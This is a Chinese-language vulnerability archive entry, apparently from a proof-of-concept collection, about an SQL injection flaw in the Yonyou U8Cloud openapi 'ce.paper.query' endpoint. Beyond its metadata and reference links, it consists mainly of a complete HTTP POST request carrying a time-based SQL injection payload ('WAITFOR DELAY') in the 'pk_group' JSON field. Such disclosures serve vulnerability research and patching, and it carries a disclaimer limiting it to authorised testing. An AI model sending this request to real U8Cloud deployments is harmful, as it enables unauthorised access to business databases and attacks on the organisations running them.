---
title: 用友U8Cloud openapi SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友U8cloud
published: '2026-02-03'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2018520816026783744
biupoc_url: https://poc.biu.life/ti/AWuXJWRNalAcyBTT8MQX99_XvPRiI4v0rzsOP3sjXIpUkl2-HjxaRXShRYmxI5RyIH3-La-FdN_RV6QHHaE
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3uapbd.refdef.query%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ufida168.com/case_detail/2981.html
- https://blog.csdn.net/wan___she__pi/article/details/138067455
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MeasureQResultAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/%E7%94%A8%E5%8F%8B
- https://cn-sec.com/archives/3371215.html
- https://www.ufida168.com/case_detail/3200.html
- https://blog.csdn.net/qq_36618918/article/details/137913919
- https://www.cnblogs.com/0day-li/p/19007070
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8_Cloud-base64%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2724440.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MultiRepChooseAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 用友U8Cloud openapi SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AWuXJWRNalAcyBTT8MQX99_XvPRiI4v0rzsOP3sjXIpUkl2-HjxaRXShRYmxI5RyIH3-La-FdN_RV6QHHaE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友U8cloud
- **收录日期**：2026-02-03
- **PoC 状态**：Public

## 描述

用友U8Cloud openapi SQL注入漏洞

## PoC

```http
POST /u8cloud/openapi/ce.paper.query?appcode=lbsj&isEncrypt=N&trantype=paperexecute HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 141
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3
Connection: close
Accept-Encoding: gzip

{
    "paperexecute": [
        {
            "pk_group": "1'; WAITFOR DELAY '0:0:4'--",
            "pk_paper": "1"
        }
    ]
}
```

独立文件：[`pocs/2026/2026_用友u8cloud-openapi-sql注入漏洞.http`](../../pocs/2026/2026_用友u8cloud-openapi-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2018520816026783744
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3uapbd.refdef.query%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ufida168.com/case_detail/2981.html
- https://blog.csdn.net/wan___she__pi/article/details/138067455
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MeasureQResultAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/%E7%94%A8%E5%8F%8B
- https://cn-sec.com/archives/3371215.html
- https://www.ufida168.com/case_detail/3200.html
- https://blog.csdn.net/qq_36618918/article/details/137913919
- https://www.cnblogs.com/0day-li/p/19007070
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8_Cloud-base64%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2724440.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MultiRepChooseAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
